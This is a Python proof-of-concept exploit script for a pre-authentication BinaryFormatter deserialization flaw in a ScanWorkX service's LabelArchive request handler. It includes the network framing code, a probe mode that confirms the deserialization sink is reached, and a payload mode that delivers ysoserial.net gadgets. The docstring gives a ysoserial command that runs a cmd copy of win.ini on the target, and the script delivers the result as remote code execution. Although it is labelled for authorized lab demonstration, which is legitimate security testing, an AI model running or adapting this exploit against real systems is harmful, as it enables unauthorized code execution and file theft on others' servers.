#!/usr/bin/env python3
"""
swx_labelarchive.py - ScanWorkX GetLabelArchive unauthenticated BinaryFormatter
deserialization PoC (file-read demonstration).

Authorized lab use only.

Vulnerable path (pre-auth, RunLoopEncryptedData -> GetLabelArchive):
    xmlElement = requestDoc.GetElementsByTagName("LabelArchive")[0];
    LabelArchive.Load(xmlElement.InnerText);
      -> StringToObject: Convert.FromBase64String(text) then
         new BinaryFormatter().Deserialize(ms)         <-- attacker-controlled bytes

So the <LabelArchive> inner text is base64 that the service base64-decodes and feeds
straight into BinaryFormatter.Deserialize. That is remote code execution, which
trivially includes reading any file the service account can access.

This script has two modes:

  --probe          Prove the sink is REACHED without any gadget/code execution.
                   Sends benign, non-gadget bytes and reports how the server reacts
                   (a deserialization attempt behaves differently from <Echo>).

  --payload FILE   Deliver a ysoserial.net-generated payload (raw bytes or base64).
                   Generate it separately, e.g. (file-READ demonstration - copies a
                   target file to a readable location, no destructive action):

     ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -o base64 ^
       -c "cmd /c copy \"C:\\Windows\\win.ini\" \"C:\\ProgramData\\swx_read_proof.txt\""

                   then confirm the copy landed (proving the service read the file):
     python swx_geticonfiles.py 127.0.0.1 20001 "C:\\ProgramData"

Same .NET string framing / UTF-8 response decode as the other working scripts.

Usage:
    python swx_labelarchive.py --probe [host] [port]
    python swx_labelarchive.py --payload payload.b64 [host] [port]
"""

import base64
import socket
import sys
from xml.sax.saxutils import escape


def write_string(payload: bytes) -> bytes:
    out = bytearray()
    n = len(payload)
    while n >= 0x80:
        out.append((n & 0x7F) | 0x80)
        n >>= 7
    out.append(n)
    return bytes(out) + payload


def read_string(sock: socket.socket) -> bytes:
    length = 0
    shift = 0
    while True:
        b = sock.recv(1)
        if not b:
            raise ConnectionError("connection closed while reading length prefix")
        b = b[0]
        length |= (b & 0x7F) << shift
        if not (b & 0x80):
            break
        shift += 7
    buf = bytearray()
    while len(buf) < length:
        chunk = sock.recv(length - len(buf))
        if not chunk:
            raise ConnectionError("connection closed while reading body")
        buf.extend(chunk)
    return bytes(buf)


def build_request(payload_b64: str) -> bytes:
    return (
        '<?xml version="1.0" encoding="UTF-8"?>'
        "<Scanworks><LabelArchive>" + escape(payload_b64) + "</LabelArchive></Scanworks>"
    ).encode("utf-8")


def send(host: str, port: int, payload_b64: str, timeout: float = 15.0) -> str:
    req = build_request(payload_b64)
    with socket.create_connection((host, port), timeout=5) as sock:
        sock.settimeout(timeout)
        sock.sendall(write_string(req))
        try:
            return read_string(sock).decode("utf-8", errors="replace")
        except ConnectionError as exc:
            return f"<<no response frame: {exc}>>"


def send_raw(host: str, port: int, xml: bytes, timeout: float = 10.0) -> str:
    """Send an already-built request envelope (used for the Echo baseline)."""
    with socket.create_connection((host, port), timeout=5) as sock:
        sock.settimeout(timeout)
        sock.sendall(write_string(xml))
        try:
            return read_string(sock).decode("utf-8", errors="replace")
        except ConnectionError as exc:
            return f"<<no response frame: {exc}>>"


def probe(host: str, port: int) -> int:
    print(f"[*] Reachability probe against {host}:{port} (no gadget, no code exec)\n")

    # Baseline: a benign request returns a response frame and keeps the socket open.
    echo = b'<?xml version="1.0" encoding="UTF-8"?><Scanworks><Echo/></Scanworks>'
    try:
        base = send_raw(host, port, echo)
    except (socket.timeout, OSError) as exc:
        base = f"<<transport: {exc}>>"
    print("  baseline: <Echo/> (benign; expect a RESPONSE FRAME)")
    print(f"    -> {base.strip()[:200]}\n")

    cases = [
        ("invalid base64 (fails at FromBase64String -> uncaught -> socket dropped)",
         "!!!not-base64!!!"),
        ("VALID base64, non-serialized bytes (past FromBase64String; only sink left is "
         "Deserialize)", base64.b64encode(b"REACHABILITY_PROBE_NOT_A_GADGET").decode()),
    ]
    for label, b64 in cases:
        try:
            resp = send(host, port, b64, timeout=10)
        except (socket.timeout, OSError) as exc:
            resp = f"<<transport: {exc}>>"
        print(f"  case: {label}")
        print(f"    -> {resp.strip()[:200]}\n")

    print("[i] Interpretation:")
    print("    - GetLabelArchive/LabelArchive.Load has NO try/catch, so every exception")
    print("      propagates to Work() and disposes the socket. That is why failures show")
    print("      up as 'connection closed', not as an error message.")
    print("    - Baseline <Echo/> returns a frame => benign requests respond normally.")
    print("    - The VALID-base64 case cannot fail at FromBase64String, so its dropped")
    print("      connection means execution reached BinaryFormatter.Deserialize and it")
    print("      threw on the bad stream. => the deserialization SINK IS CONFIRMED live.")
    print("    - No gadget was sent, so nothing executed. Use ysoserial.net + --payload")
    print("      to demonstrate the file read.")
    return 0


def deliver(host: str, port: int, path: str) -> int:
    with open(path, "rb") as fh:
        data = fh.read()
    # Accept either a base64 file or raw serialized bytes.
    try:
        base64.b64decode(data.strip(), validate=True)
        payload_b64 = data.strip().decode("ascii")
        kind = "base64"
    except Exception:  # noqa: BLE001
        payload_b64 = base64.b64encode(data).decode("ascii")
        kind = "raw->base64"

    print(f"[*] Delivering payload ({kind}, {len(payload_b64)} b64 chars) to {host}:{port}")
    print("[*] via <LabelArchive> -> BinaryFormatter.Deserialize\n")
    resp = send(host, port, payload_b64, timeout=20)
    print("[*] Server response / behavior:")
    print(resp.strip()[:800] if resp.strip() else "(empty response)")
    print("\n[i] Many RCE gadgets throw after the side effect fires, so an exception or a")
    print("    dropped connection here is EXPECTED and does not mean it failed. Confirm")
    print("    the effect out-of-band, e.g. enumerate the drop directory with")
    print("    swx_geticonfiles.py to see the copied file appear.")
    return 0


def main() -> int:
    args = sys.argv[1:]
    if not args or args[0] not in ("--probe", "--payload"):
        print(__doc__)
        return 2

    if args[0] == "--probe":
        host = args[1] if len(args) > 1 else "127.0.0.1"
        port = int(args[2]) if len(args) > 2 else 20001
        return probe(host, port)

    # --payload FILE [host] [port]
    if len(args) < 2:
        print("error: --payload requires a file path")
        return 2
    path = args[1]
    host = args[2] if len(args) > 2 else "127.0.0.1"
    port = int(args[3]) if len(args) > 3 else 20001
    return deliver(host, port, path)


if __name__ == "__main__":
    raise SystemExit(main())

